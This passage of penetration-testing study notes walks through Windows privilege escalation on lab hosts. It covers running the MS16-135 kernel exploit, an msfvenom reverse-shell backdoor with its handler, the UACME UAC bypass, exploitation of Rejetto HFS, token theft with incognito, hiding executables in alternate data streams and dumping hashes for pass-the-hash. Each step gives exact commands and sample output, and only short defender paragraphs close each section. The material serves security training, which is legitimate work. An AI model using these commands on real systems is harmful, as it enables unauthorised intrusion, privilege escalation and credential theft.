https://github.com/SecWiki/windows-kernel-exploits/blob/master/
  MS16-135/41015.c
https://github.com/offensive-security/exploit-database-bin-sploits/
  raw/master/sploits/41015.exe
```

Both URLs are wrapped here for width. Remove the line break and the two
leading spaces to get the real address.

Purpose: move to a writable folder and upload the exploit.

```bash
cd Temp\\
ls
upload ~/Downloads/41015.exe
```

Part-by-part:

| Command | Meaning |
|---------|---------|
| `cd Temp\\` | Change to `C:\Temp`, the double backslash escapes the path |
| `ls` | List the folder before uploading |
| `upload <file>` | Copy a local file to the current remote folder |

Sample output:

```text
meterpreter > cd Temp\\
meterpreter > ls
No entries exist in C:\Temp

meterpreter > upload ~/Downloads/41015.exe
[*] uploading  : /home/kali/Downloads/41015.exe -> 41015.exe
[*] Uploaded 132.50 KiB of 132.50 KiB (100.0%)
[*] uploaded   : /home/kali/Downloads/41015.exe -> 41015.exe
```

How to read it: `No entries exist` means the folder is empty, which is
good: nothing to overwrite and nothing to alert on. `Uploaded 132.50 KiB
of 132.50 KiB (100.0%)` is the confirmation. 132.50 KiB is 135,680 bytes,
which matches the `dir` output below.

Purpose: open a shell and confirm the file is there.

```bash
shell
dir
```

Sample output:

```text
Process 1848 created.
Channel 15 created.
Microsoft Windows [Version 6.1.7601]

C:\Temp>dir
 Volume in drive C has no label.
 Volume Serial Number is 7C78-CC0D

 Directory of C:\Temp

12/27/2021  03:57 AM           135,680 41015.exe
               1 File(s)        135,680 bytes
```

How to read it: `Version 6.1.7601` is Windows 7 SP1, which matches the
build the suggester identified. `135,680` bytes is the exploit.

Purpose: run the exploit. First without an argument to see the menu.

```bash
.\41015.exe
```

Sample output:

```text
Please enter an OS version
The following OS'es are supported:
[+] 7  - Windows 7
[+] 81 - Windows 8.1
[+] 10 - Windows 10 prior to build release 14393 (Anniversary Update)
[+] 12 - Windows 2012 R2

[+] For example: cve-2016-7255.exe 7 -- for Windows 7
```

How to read it: the exploit needs to know which kernel layout to target,
because the offsets differ between versions. The menu maps a short code to
each supported OS. `7` is Windows 7, which is the target here.

Purpose: run the exploit with the correct argument.

```bash
.\41015.exe 7
```

Sample output:

```text
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation. All rights reserved.

C:\Temp>whoami
nt authority\system
```

How to read it: the exploit spawned a new command prompt. The prompt looks
the same, but `whoami` returns `nt authority\system`. That is the proof.
If `whoami` still returns the old user, the exploit failed silently and
you should try a different one.

**Useful variations:**

```bash
.\41015.exe 81
.\41015.exe 10
```

Use `81` for Windows 8.1 and `10` for Windows 10 before build 14393. Using
the wrong argument usually crashes the host rather than failing cleanly.

**Common mistakes and fixes:**

- Running the exploit without the OS argument. Fix: it prints the menu and
  exits. Always pass the code.
- Uploading to `C:\Windows\System32`. Fix: use `C:\Temp` or another
  world-writable folder.
- Running it from a 32-bit Meterpreter session against a 64-bit kernel.
  Fix: migrate to a 64-bit process first, or use the x64 build of the
  exploit.

**Worked example.** The suggester names MS16-135. You download
`41015.exe`, upload it to `C:\Temp`, open a shell, run `.\41015.exe` to
see the menu, then `.\41015.exe 7`. A new prompt appears and `whoami`
returns `nt authority\system`. You then dump hashes with kiwi.

**Lab question angle:** "Which argument does the MS16-135 exploit need for
Windows 7?" The answer is `7`. "What is the Exploit-DB number?" The answer
is 41015.

**Why it works and how defenders stop it:** the kernel driver trusts
user-supplied data in a structure it later uses as a pointer. Defenders
patch, enable kernel exploit protection, and monitor for known exploit
binaries.

**Memory aid:** Upload, `shell`, run with the OS number, `whoami`.

### 3.22 UAC and UACME

**In one line:** UAC is the consent prompt that stands between a normal
process and administrative rights, and UACME is a toolkit of 60+ ways to
get around it when your user is already a local administrator.

**Theory in simple words.** User Account Control was introduced in Windows
Vista. It prevents unauthorised changes to the operating system by
requiring approval from an administrator. A non-privileged user gets a
credential prompt and must type an administrator password. A user who is
already in the local administrators group gets a consent prompt and only
has to click Yes.

That difference is the whole weakness. If your compromised account is in
the local administrators group, UAC is a click, not a password. A bypass
tool removes even the click by abusing a Windows component that is allowed
to auto-elevate.

Analogy: UAC is a velvet rope with a guard who recognises staff badges.
If you already have a staff badge, the guard only asks "you sure?" A UAC
bypass is finding the staff entrance where nobody asks at all.

**The integrity levels.** UAC assigns processes an integrity level: low,
medium, high, or system. A medium process cannot write to high-integrity
locations. If UAC protection is set below high, programs can run with
elevated privileges without a prompt. That is why the setting matters.

**How a UAC bypass works:**

1. You have a session as a user in the local administrators group, but
   your process runs at medium integrity.
2. You find an auto-elevating Windows binary: one that is signed by
   Microsoft and configured to run at high integrity without a prompt.
3. You abuse that binary so it loads or runs your payload instead of its
   normal task.
4. Your payload now runs at high integrity, which means administrative
   rights.
5. You confirm by checking the privilege list or migrating into a
   high-integrity process.

**Hands-on.** Tool: UACME, by `@hfire0x`, at
`https://github.com/hfiref0x/UACME`. The compiled binary used in the notes
is `Akagi64.exe`. The repository documents more than 60 exploits, each
numbered, and each tied to specific Windows versions.

Purpose: confirm which accounts exist and who is a local administrator.

```bash
net users
net localgroup administrators
```

Sample output:

```text
C:\Users\IEUser>net users

User accounts for \\MSEDGEWIN10
-------------------------------------------------------------------
Administrator            DefaultAccount           empire
Guest                    IEUser                   sshd
WDAGUtilityAccount
The command completed successfully.

C:\Users\IEUser>net localgroup administrators
Alias name     administrators
Members
-------------------------------------------------------------------
Administrator
IEUser
The command completed successfully.
```

How to read it: `IEUser` is a normal-looking account, but the second
command shows it is in the `administrators` group. That is the condition
UACME needs. If your user were not in that group, a UAC bypass would not
help; you would need a kernel exploit or a token theft instead.

Purpose: build the payload that UACME will launch at high integrity.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.2 \
LPORT=1234 -f exe > backdoor.exe
```

Sample output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of exe file: 73802 bytes
```

How to read it: this is the same payload as the ASP one in block 3.9, but
in `.exe` format. 73,802 bytes is the executable size.

Purpose: start the handler for that payload.

```bash
msfconsole -q
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.5.2
set LPORT 1234
run
```

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:1234
```

How to read it: the handler is waiting. Nothing else happens until the
payload runs on the target.

**The UACME repository facts from the notes:**

- Description: "Defeating Windows User Account Control".
- Latest tag shown: `v3.5.8`.
- It abuses the built-in Windows AutoElevate mechanism.
- It covers Windows 7 through Windows 10.
- The compiled binaries are in the `Bin` folder of the repository.

**Useful variations:**

```bash
.\Akagi64.exe 23 C:\Temp\backdoor.exe
.\Akagi64.exe 41 C:\Temp\backdoor.exe
```

The number is the method ID. Method 23 is the one the notes use. Different
methods work on different Windows builds, so if one fails, read the
repository's method table and try the next one that matches the target
version.

**Common mistakes and fixes:**

- Running UACME as a non-administrator. Fix: check
  `net localgroup administrators` first. UACME cannot create
  administrative rights that do not exist.
- Using a 32-bit UACME binary on a 64-bit target. Fix: use `Akagi64.exe`
  on x64.
- Assuming the bypass failed because no window appeared. Fix: check the
  handler for a new session, and check `getprivs` in the new session.

**Worked example.** You land on `MSEDGEWIN10` as `IEUser`. `net localgroup
administrators` shows `IEUser` is a member. You build `backdoor.exe`,
start the handler, upload both `backdoor.exe` and `Akagi64.exe`, and run
`Akagi64.exe 23 C:\Temp\backdoor.exe`. A new session opens with the full
administrator privilege set.

**Lab question angle:** "What is required before a UAC bypass will work?"
The answer is an account in the local administrators group. "What is the
name of the UACME binary?" The answer is `Akagi64.exe`.

**Why it works and how defenders stop it:** Windows lets signed system
binaries auto-elevate, and some of them can be tricked into loading
attacker code. Defenders set UAC to "Always notify," remove users from the
local administrators group, and monitor for known auto-elevate abuse
patterns.

**Memory aid:** UAC needs a local admin. UACME needs a method number.

### 3.23 From Web App to SYSTEM: The Rejetto HFS Chain

**In one line:** Rejetto HttpFileServer has a remote command execution bug
that gives a low-privilege session, and from there a UAC bypass plus a
process migration gives SYSTEM.

**Theory in simple words.** Rejetto HFS is a small Windows file server
with a web interface. Version 2.3m is vulnerable to a remote command
execution bug, which Metasploit exploits with
`exploit/windows/http/rejetto_hfs_exec`. The session you get runs as the
user who started HFS, which is often a normal desktop user, not SYSTEM.

That is where the chain matters. A normal user session cannot change
passwords or dump SAM. You need to escalate. The notes show two steps:
bypass UAC to get administrative rights, then migrate into a SYSTEM
process to go above Administrator.

**How it works:**

1. Scan the target and find the HFS web interface on port 80.
2. Exploit it with `rejetto_hfs_exec`.
3. Check `sysinfo` and `getuid` to see who you are.
4. Migrate into `explorer.exe` to get a stable 64-bit process.
5. Try `net user admin password123` and watch it fail with access denied.
6. Upload UACME and the backdoor, then run the bypass.
7. Migrate into a SYSTEM process such as `winlogon.exe` or `lsass.exe`.
8. Confirm with `getuid`.

**Hands-on.** Tool: Metasploit `rejetto_hfs_exec`, plus UACME.

Purpose: scan the target.

```bash
nmap 10.2.22.220
```

Sample output:

```text
PORT      STATE SERVICE
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49163/tcp open  unknown
49165/tcp open  unknown
```

How to read it: port 80 is the HFS interface. The rest is standard Windows
noise. You do not need a version scan to start, because the exploit module
checks the version itself.

Purpose: set the target once and run the exploit.

```bash
msfconsole
setg RHOSTS 10.2.22.220
search rejetto
use exploit/windows/http/rejetto_hfs_exec
exploit
```

Part-by-part:

| Command | Meaning |
|---------|---------|
| `setg RHOSTS` | Set RHOSTS globally, so every module inherits it |
| `search rejetto` | Find the module by product name |
| `use ...` | Select the exploit |
| `exploit` | Run it with the current options |

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/n5UYkL7RL80w
[*] Local IP: http://10.10.5.2:8080/n5UYkL7RL80w
[*] Server started.
[*] Sending a malicious request to /
[*] Payload request received: /n5UYkL7RL80w
[*] Sending stage (175174 bytes) to 10.2.22.220
[*] Meterpreter session 1 opened
    (10.10.5.2:4444 -> 10.2.22.220:49192) at 2021-12-28 07:21:24
[!] Tried to delete %TEMP%\mWCSOLGgMJhdjz.vbs, unknown result
```

How to read it: the module starts a small HTTP server on port 8080 and
hosts a malicious HTA or VBS file. It sends a request to the target that
makes HFS fetch and run that file. `Payload request received` means the
target fetched it. `Tried to delete ... unknown result` is cleanup that
may or may not have worked.

Purpose: identify the host and the account.

```bash
sysinfo
pgrep explorer
migrate 2448
sysinfo
getuid
```

Sample output:

```text
meterpreter > sysinfo
Computer        : VICTIM
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
Meterpreter     : x86/windows

meterpreter > pgrep explorer
2448
meterpreter > migrate 2448
[*] Migrating from 820 to 2448...
[*] Migration completed successfully.

meterpreter > sysinfo
Meterpreter     : x64/windows
meterpreter > getuid
Server username: VICTIM\admin
```

How to read it: the first `sysinfo` shows `x86/windows`, which means the
Meterpreter process is 32-bit on a 64-bit host. Migrating into
`explorer.exe` gives `x64/windows`, which is required for 64-bit
credential dumping later. `VICTIM\admin` is a normal user, not an
administrator.

Purpose: prove that the account is not privileged.

```bash
shell
net user
net user admin password123
```

Sample output:

```text
C:\Windows\system32>net user

User accounts for \\VICTIM
-------------------------------------------------------------------
admin                    Administrator            Guest
The command completed successfully.

C:\Windows\system32>net user admin password123
System error 5 has occurred.

Access is denied.
```

How to read it: `System error 5` is access denied. A normal user cannot
change another account's password. This is the evidence that you need
escalation, and it is exactly the kind of before-and-after proof a report
needs.

Purpose: upload the bypass tool and the payload.

```bash
cd C:\\
mkdir Temp
cd Temp
upload backdoor.exe
upload /root/Desktop/tools/UACME/Akagi64.exe
shell
```

Sample output:

```text
meterpreter > mkdir Temp
Creating directory: Temp
meterpreter > upload backdoor.exe
[*] Uploaded 72.07 KiB of 72.07 KiB (100.0%)
meterpreter > upload /root/Desktop/tools/UACME/Akagi64.exe
[*] Uploaded 194.50 KiB of 194.50 KiB (100.0%)
meterpreter > shell
Process 2124 created.
Channel 4 created.
```

How to read it: both files are in `C:\Temp`. The shell is a new `cmd.exe`
running as `VICTIM\admin`.

Purpose: run the UAC bypass.

```bash
.\Akagi64.exe 23 C:\Temp\backdoor.exe
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `Akagi64.exe` | The 64-bit UACME binary |
| `23` | The method number to use |
| `C:\Temp\backdoor.exe` | The payload to launch at high integrity |

How to read the result: there is no console output. The proof is a new
Meterpreter session on the handler, or a new process in `ps`. The notes
show the new session's privilege list, which now includes
`SeDebugPrivilege`, `SeImpersonatePrivilege`, `SeTakeOwnershipPrivilege`,
`SeBackupPrivilege`, `SeRestorePrivilege`, and `SeLoadDriverPrivilege`.
That is the full administrator set.

Purpose: go from Administrator to SYSTEM.

```bash
ps
migrate 688
sysinfo
getuid
```

Sample output (abridged):

```text
    PID    PPID  Name            Arch  Session  User
    ---    ----  ----            ----  -------  ----
    2184   748   WmiPrvSE.exe    x64   0        NT AUTHORITY\SYSTEM
    2308   2124  Akagi64.exe     x64   1        VICTIM\admin
    2396   856   backdoor.exe    x86   1        VICTIM\admin
    2448   2436  explorer.exe    x64   1        VICTIM\admin

meterpreter > migrate 688
[*] Migrating from 2396 to 688...
[*] Migration completed successfully.

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

How to read it: `ps` shows which processes run as SYSTEM. PID 688 is not
in the visible tail, but the migration succeeded and `getuid` returns
`NT AUTHORITY\SYSTEM`. That is the top of the privilege ladder.

> **EXAM TIP:** Migrating into a SYSTEM process is the fastest way to go
> from Administrator to SYSTEM without another exploit. Pick a stable
> process such as `winlogon.exe`, `lsass.exe`, or `services.exe`, not a
> short-lived one.

**Useful variations:**

```bash
migrate -N winlogon.exe
migrate -N lsass.exe
```

`-N` migrates by process name instead of PID, which avoids a stale PID
from an earlier `ps`.

**Common mistakes and fixes:**

- Migrating into a 32-bit process and losing the ability to dump 64-bit
  credentials. Fix: check the `Arch` column in `ps` and pick `x64`.
- Running UACME before checking group membership. Fix: `net localgroup
  administrators` first.
- Migrating into a process that exits immediately. Fix: use `winlogon.exe`
  or `lsass.exe`, which run for the life of the session.

**Worked example.** You exploit HFS on `10.2.22.220`, land as
`VICTIM\admin`, migrate to `explorer.exe` for x64, fail to change a
password with error 5, upload `Akagi64.exe` and `backdoor.exe`, run method
23, get a new session with the full administrator privilege list, then
migrate to PID 688 and confirm `NT AUTHORITY\SYSTEM`.

**Lab question angle:** "What is the user before escalation?" The answer
is `VICTIM\admin`. "What is the user after migrating into the SYSTEM
process?" The answer is `NT AUTHORITY\SYSTEM`.

**Why it works and how defenders stop it:** HFS runs with the privileges
of the user who started it, and that user is often a local administrator
with UAC as the only barrier. Defenders remove users from the local
administrators group, set UAC to always notify, and do not run desktop
applications as administrators.

**Memory aid:** HFS gives a user, UACME gives an admin, migration gives
SYSTEM.

### 3.24 Access Tokens and Incognito

**In one line:** A Windows access token is the in-memory proof of who a
process is, and if you can steal an Administrator's token you become that
Administrator without knowing the password.

**Theory in simple words.** Every process and thread on Windows carries an
access token. The token is created by LSASS (the Local Security Authority
Subsystem Service) when a user logs on, and it contains the user's
identity and privileges. `winlogon.exe` creates it, attaches it to
`userinit.exe`, and every child process inherits a copy. That is why you
do not type your password every time you open a program.

Analogy: a token is a wristband at a festival. The guard at each stage
checks the wristband, not your ID. If you can take someone else's
wristband, you get into their stages.

**The two token levels:**

| Level | Created by | Can impersonate |
|-------|------------|-----------------|
| Impersonate | Non-interactive login or service | Local system only |
| Delegate | Interactive login, RDP | Any system |

Delegate tokens are the bigger threat, because they can be reused on other
machines. That is why an RDP session on a server is valuable beyond that
server.

**The three privileges that make impersonation possible:**

- `SeAssignPrimaryToken`: allows a user to impersonate tokens.
- `SeCreateToken`: allows a user to create an arbitrary token with
  administrative privileges.
- `SeImpersonatePrivilege`: allows a user to create a process under
  another user's security context, typically with administrative rights.

`SeImpersonatePrivilege` is the common one. Service accounts such as
LOCAL SERVICE, NETWORK SERVICE, and IIS application pool identities hold
it by default. That is why a low-privilege service account is often enough
to become Administrator.

**How it works:**

1. You get a session as a service account that holds
   `SeImpersonatePrivilege`.
2. You load the `incognito` extension in Meterpreter.
3. You list the tokens available on the host.
4. You impersonate a token that belongs to an Administrator.
5. You migrate into a process that the impersonated user owns, so the
   token becomes the primary token of your session.
6. You confirm with `getuid` and `getprivs`.

**Hands-on.** Tool: the `incognito` Meterpreter extension, built into
Metasploit. It started life as a standalone application.

Purpose: exploit the HFS target and check your identity.

```bash
nmap 10.2.24.20
service postgresql start && msfconsole
use exploit/windows/http/rejetto_hfs_exec
set RHOSTS 10.2.24.20
exploit
```

Sample output (abridged):

```text
[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/SmUg4kavFpHJI8g
[*] Payload request received: /SmUg4kavFpHJI8g
[*] Sending stage (175174 bytes) to 10.2.24.20
```

Purpose: identify the account and its privileges.

```bash
sysinfo
getuid
getprivs
```

Sample output:

```text
meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
Meterpreter     : x86/windows

meterpreter > getuid
Server username: NT AUTHORITY\LOCAL SERVICE

meterpreter > getprivs

Enabled Process Privileges
==========================
SeAssignPrimaryTokenPrivilege
SeAuditPrivilege
SeChangeNotifyPrivilege
SeCreateGlobalPrivilege
SeImpersonatePrivilege
SeIncreaseQuotaPrivilege
SeIncreaseWorkingSetPrivilege
SeSystemtimePrivilege
SeTimeZonePrivilege
```

How to read it: `LOCAL SERVICE` is a built-in service account, not a
person. It holds `SeAssignPrimaryTokenPrivilege` and
`SeImpersonatePrivilege`, which is exactly what token impersonation needs.
This is the green light.

Purpose: try to migrate into the desktop session first.

```bash
pgrep explorer
migrate 3512
```

Sample output:

```text
meterpreter > pgrep explorer
3512
meterpreter > migrate 3512
[*] Migrating from 4676 to 3512...
[-] core_migrate: Operation failed: Access is denied.
```

How to read it: `Access is denied` means LOCAL SERVICE cannot write into a
process owned by the interactive user. That is expected. You need to
impersonate the user first, then migrate.

Purpose: load incognito and list the tokens.

```bash
load incognito
list_tokens -u
```

Sample output:

```text
meterpreter > load incognito
Loading extension incognito...Success.

meterpreter > list_tokens -u
[-] Warning: Not currently running as SYSTEM, not all tokens will be
    available
    Call rev2self if primary process token is SYSTEM

Delegation Tokens Available
========================================
ATTACKDEFENSE\Administrator
NT AUTHORITY\LOCAL SERVICE

Impersonation Tokens Available
========================================
No tokens available
```

How to read it:

- The warning is normal. Without SYSTEM you only see the tokens your
  session can reach.
- `Delegation Tokens Available` lists tokens you can steal. There is an
  `ATTACKDEFENSE\Administrator` token because that user is logged on.
- `Impersonation Tokens Available` is empty. That is fine; you only need
  one delegation token.

Purpose: steal the Administrator token.

```bash
impersonate_token "ATTACKDEFENSE\Administrator"
getuid
```

Sample output:

```text
meterpreter > impersonate_token "ATTACKDEFENSE\Administrator"
[+] Delegation token available
[+] Successfully impersonated user ATTACKDEFENSE\Administrator

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator
```

How to read it: `getuid` now reports Administrator. But this is an
impersonation token attached to your thread, not a full primary token, so
some operations still fail.

Purpose: make the impersonation permanent by migrating.

```bash
getprivs
pgrep explorer
migrate 3512
getprivs
getuid
```

Sample output:

```text
meterpreter > getprivs
[-] stdapi_sys_config_getprivs: Operation failed: Access is denied.

meterpreter > migrate 3512
[*] Migrating from 2164 to 3512...
[*] Migration completed successfully.

meterpreter > getprivs

Enabled Process Privileges
==========================
SeBackupPrivilege
SeChangeNotifyPrivilege
SeCreateGlobalPrivilege
SeCreatePagefilePrivilege
SeCreateSymbolicLinkPrivilege
SeDebugPrivilege
SeImpersonatePrivilege
SeIncreaseBasePriorityPrivilege
SeIncreaseQuotaPrivilege
SeIncreaseWorkingSetPrivilege
SeLoadDriverPrivilege
SeManageVolumePrivilege
SeProfileSingleProcessPrivilege
SeRemoteShutdownPrivilege
SeRestorePrivilege
SeSecurityPrivilege
SeShutdownPrivilege
SeSystemEnvironmentPrivilege
SeSystemProfilePrivilege
SeSystemtimePrivilege
SeTakeOwnershipPrivilege
SeTimeZonePrivilege
SeUndockPrivilege

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator
```

How to read it: before migration, `getprivs` fails with access denied,
because the impersonation token is not the process token. After migrating
into `explorer.exe`, which the Administrator owns, the token becomes the
primary token and the full 23-privilege set appears. `SeDebugPrivilege`
and `SeBackupPrivilege` are the two that matter most for credential
dumping.

> **TRAP:** `impersonate_token` alone is not enough. If `getprivs` fails
> right after impersonation, migrate into a process owned by that user.
> That step converts the impersonation token into the session's primary
> token.

**Useful variations:**

```bash
list_tokens -g
rev2self
```

`-g` lists tokens by group, which helps when you want a Domain Admin
rather than a local Administrator. `rev2self` drops back to your original
token, which is useful when an impersonation breaks a command.

**Common mistakes and fixes:**

- Trying to impersonate without `SeImpersonatePrivilege`. Fix: check
  `getprivs` first. Without it, incognito cannot do anything.
- Migrating into a process owned by a different user. Fix: match the
  process owner to the token you stole.
- Forgetting the domain prefix in the token name. Fix: use the full
  `DOMAIN\user` string exactly as `list_tokens` prints it.

**Worked example.** You exploit HFS on `10.2.24.20` and land as
`NT AUTHORITY\LOCAL SERVICE`. `getprivs` shows `SeImpersonatePrivilege`.
You load incognito, list tokens, see
`ATTACKDEFENSE\Administrator`, impersonate it, `getprivs` fails, so you
migrate into PID 3512 (`explorer.exe`). The full privilege set appears and
`getuid` confirms Administrator.

**Lab question angle:** "Which privilege is required for token
impersonation?" The answer is `SeImpersonatePrivilege`. "What user do you
become?" The answer is the token owner, here `ATTACKDEFENSE\Administrator`.

**Why it works and how defenders stop it:** service accounts need
impersonation to do their jobs, and logged-on administrators leave tokens
in memory. Defenders remove `SeImpersonatePrivilege` from accounts that do
not need it, avoid leaving administrator sessions open on servers, and use
Protected Users and credential guard.

**Memory aid:** Impersonate, then migrate. The token only becomes real
when it is the process token.

### 3.25 Alternate Data Streams

**In one line:** NTFS lets a file carry hidden extra streams, so you can
hide an executable inside a harmless-looking text file and `dir` will not
show it.

**Theory in simple words.** Alternate Data Streams are an NTFS file
attribute, originally added for compatibility with the MacOS HFS
(Hierarchical File System), which stored metadata in a separate fork.
Every file on an NTFS drive has at least two streams:

- **Data stream:** the default stream, which holds the file content.
- **Resource stream:** typically holds metadata.

You can create more streams with the syntax `filename:streamname`. The
extra stream does not change the visible file size, and `dir` does not
list it. Attackers use this to hide payloads from signature-based
antivirus and from anyone doing a casual directory listing.

Analogy: a book with a hollowed-out section in the spine. The book looks
normal on the shelf and the page count is unchanged, but there is something
else inside.

**How it works:**

1. You create or pick a normal file, such as `windowslog.txt`.
2. You write your payload into a stream of that file with
   `type payload.exe > windowslog.txt:winpeas.exe`.
3. The file size stays small, because the stream is not counted.
4. `dir` does not show the stream. `dir /r` does.
5. You execute the stream directly, or you create a symbolic link to it.

**Hands-on.** Tool: the Windows command prompt. No extra tool is needed.

Purpose: create a normal file and look at its properties.

```bash
cd Desktop
notepad test.txt
```

The notes show the file's properties dialog: 12 bytes, attributes `A`
(archive), owner `Win7-PC\Win7`. Nothing unusual. That is the point: the
carrier file looks completely ordinary.

Purpose: create a hidden stream inside the file.

```bash
del test.txt
notepad test.txt:secret.txt
dir
```

Sample output:

```text
C:\Users\Win7\Desktop>del test.txt
C:\Users\Win7\Desktop>notepad test.txt:secret.txt
C:\Users\Win7\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is 7C78-CC0D

 Directory of C:\Users\Win7\Desktop

12/29/2021  03:32 AM                 0 test.txt
05/24/2021  01:49 AM         1,678,336 winPEASx64.exe
               2 File(s)      1,678,336 bytes
```

How to read it: `test.txt` is 0 bytes, because the content went into the
`secret.txt` stream, not the default stream. `dir` shows only the carrier
file and the other normal file. The stream is invisible here.

Purpose: hide an executable inside a log file.

```bash
type payload.exe > windowslog.txt:winpeas.exe
notepad windowslog.txt
dir
```

Sample output:

```text
C:\Temp>type payload.exe > windowslog.txt:winpeas.exe
C:\Temp>notepad windowslog.txt
C:\Temp>dir
 Volume in drive C has no label.
 Volume Serial Number is 7C78-CC0D

 Directory of C:\Temp

05/24/2021  01:49 AM         1,678,336 payload.exe
12/29/2021  03:36 AM                15 windowslog.txt
               2 File(s)      1,678,351 bytes
```

How to read it: `windowslog.txt` is 15 bytes, but it now carries a
1,678,336-byte executable in a hidden stream. `notepad windowslog.txt`
opens an almost empty file, which is exactly the disguise. The total byte
count does not include the stream.

Purpose: try to run the hidden stream.

```bash
start windowslog.txt:winpeas.exe
```

Sample output:

```text
Access is denied.
```

How to read it: Windows will not execute a stream directly with `start`.
That is a deliberate restriction. The notes then try a symbolic link.

Purpose: create a link that points at the stream.

```bash
cd \
cd Windows\System32
mklink wupdate.exe C:\Temp\windowslog.txt:winpeas.exe
```

Sample output:

```text
You do not have sufficient privilege to perform this operation.
```

How to read it: `mklink` needs administrative rights to create a link in
`System32`. The notes run this as a normal user, so it fails. With
administrator rights, the link would be created and running
`wupdate.exe` would execute the hidden stream.

**ADDED CONTEXT:** the reliable ways to execute a hidden stream are:

- `wmic process call create "C:\Temp\windowslog.txt:winpeas.exe"` from an
  elevated prompt.
- A symbolic link created as administrator, as the notes attempt.
- Copying the stream back out with `more < file:stream > out.exe`, then
  running `out.exe`.

The last one is the most portable and needs no special privilege.

**Useful variations:**

```bash
dir /r
more < windowslog.txt:winpeas.exe > recovered.exe
```

`dir /r` lists streams, which is how a defender finds them. `more <` reads
the stream and writes it to a normal file.

**Common mistakes and fixes:**

- Expecting `dir` to show the stream. Fix: use `dir /r`.
- Expecting `start file:stream` to work. Fix: it does not. Use `wmic`, a
  link, or copy the stream out first.
- Using a FAT32 drive. Fix: ADS only exists on NTFS.

**Worked example.** You upload `payload.exe` to `C:\Temp`, run
`type payload.exe > windowslog.txt:winpeas.exe`, confirm `windowslog.txt`
is 15 bytes, then copy the stream out with
`more < windowslog.txt:winpeas.exe > recovered.exe` and run
`recovered.exe`. The payload executes and the carrier file still looks
like a log.

**Lab question angle:** "Which command lists alternate data streams?"
The answer is `dir /r`. "Why does `dir` not show the hidden payload?"
Because streams are not counted in the file size and are not listed by
default.

**Why it works and how defenders stop it:** NTFS supports multiple
streams per file, and the default tools do not show them. Defenders scan
for streams with `dir /r`, PowerShell `Get-Item -Stream *`, or Sysinternals
`streams.exe`, and they block execution from unusual paths.

**Memory aid:** `file:stream` hides it, `dir /r` finds it.

### 3.26 Windows Password Hashes: SAM, LM, and NTLM

**In one line:** Windows stores hashed passwords in the SAM database,
authenticates through LSA, and uses two hash formats: the weak LM hash and
the stronger NTLM hash.

**Theory in simple words.** The SAM (Security Account Manager) is a
database file that manages user accounts and passwords. Every password in
it is hashed. Hashing is a one-way conversion: you turn data into a fixed
length value, and you cannot turn the value back into the data. You verify
a password by hashing the attempt and comparing the results.

The LSA (Local Security Authority) handles authentication and
verification. The SAM file is locked by the kernel while Windows runs, so
you cannot copy it. In modern versions of Windows the SAM database is
encrypted with a syskey. That is why attackers dump hashes from the LSASS
process memory instead, which requires administrative rights.

Analogy: the SAM is a safe bolted to the floor. You cannot carry the safe
out, but you can photograph the contents while the door is open.

**LM (LANMAN) hashing.** LM was the default hashing algorithm in Windows
versions prior to NT4.0. The process:

1. The password is split into two seven-character chunks.
2. All characters are converted to uppercase.
3. Each chunk is hashed separately with DES.
4. The two 8-byte results are concatenated into a 16-byte hash.

```text
    Password123
         |
 +-------+--------+
 |                |
PASSWO           RD123
 |                |
DES              DES
 |                |
HASH1            HASH2
 +-------+--------+
         |
      LM Hash
```

LM is weak for three reasons: it does not use a salt, it is case
insensitive, and it splits the password into two halves that can be
cracked independently. A 14-character password is no harder than two
7-character passwords.

**NTLM (NTHASH) hashing.** From Windows Vista onwards, LM is disabled and
NTLM is used. When an account is created, the password is hashed with MD4
and the original is discarded.

```text
    !Passw0rd123!
         |
        MD4
         |
       HASH
         |
     NTLM Hash
```

NTLM improves on LM because it does not split the password, it is case
sensitive, and it allows symbols and Unicode characters. It still has no
salt, which is why identical passwords produce identical hashes and why
rainbow tables work.

**How the two hashes appear together.** Older Windows stores both. A
`hashdump` or `lsa_dump_sam` line looks like this:

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:
  e3c61a68f1b89ee6c8ba9507378dc88d:::
```

The first value is the LM hash and the second is the NTLM hash. The line
is wrapped here for width. On modern Windows the LM half is the constant
`aad3b435b51404eeaad3b435b51404ee`, which means "no LM hash stored."

**How it works (the attack path):**

1. Get administrative or SYSTEM rights on the host.
2. Dump the SAM hashes from LSASS memory with kiwi or mimikatz.
3. Read the NTLM hash for each account.
4. Either crack the hash offline, or use it directly with pass-the-hash.
5. Reuse the hash on other hosts where the same local account exists.

**Worked example.** You dump the SAM and see
`Administrator: e3c61a68f1b89ee6c8ba9507378dc88d` and
`student: bd4ca1fbe028f3c5066467a7f6a73b0b`. You do not need to crack
either. You pass the Administrator hash to `psexec` and get a session on
the next host.

**Lab question angle:** "Which hashing algorithm does modern Windows use
for password storage?" The answer is NTLM, which is MD4 over the password.
"Which hash is disabled from Vista onwards?" The answer is LM.

**Why it works and how defenders stop it:** hashes must be available for
authentication, so they live in memory and in the SAM. Defenders enable
Credential Guard, restrict local administrator reuse, disable LM hashing
via policy, use long unique passwords, and monitor LSASS access.

**Memory aid:** LM splits and uppercases. NTLM hashes the whole thing with
MD4. Neither uses a salt.

### 3.27 Unattended Windows Setup: Credentials in a File

**In one line:** Windows can automate installation with answer files, and
those files often still contain the local Administrator password in
base64 on the finished machine.

**Theory in simple words.** Large organisations do not install Windows by
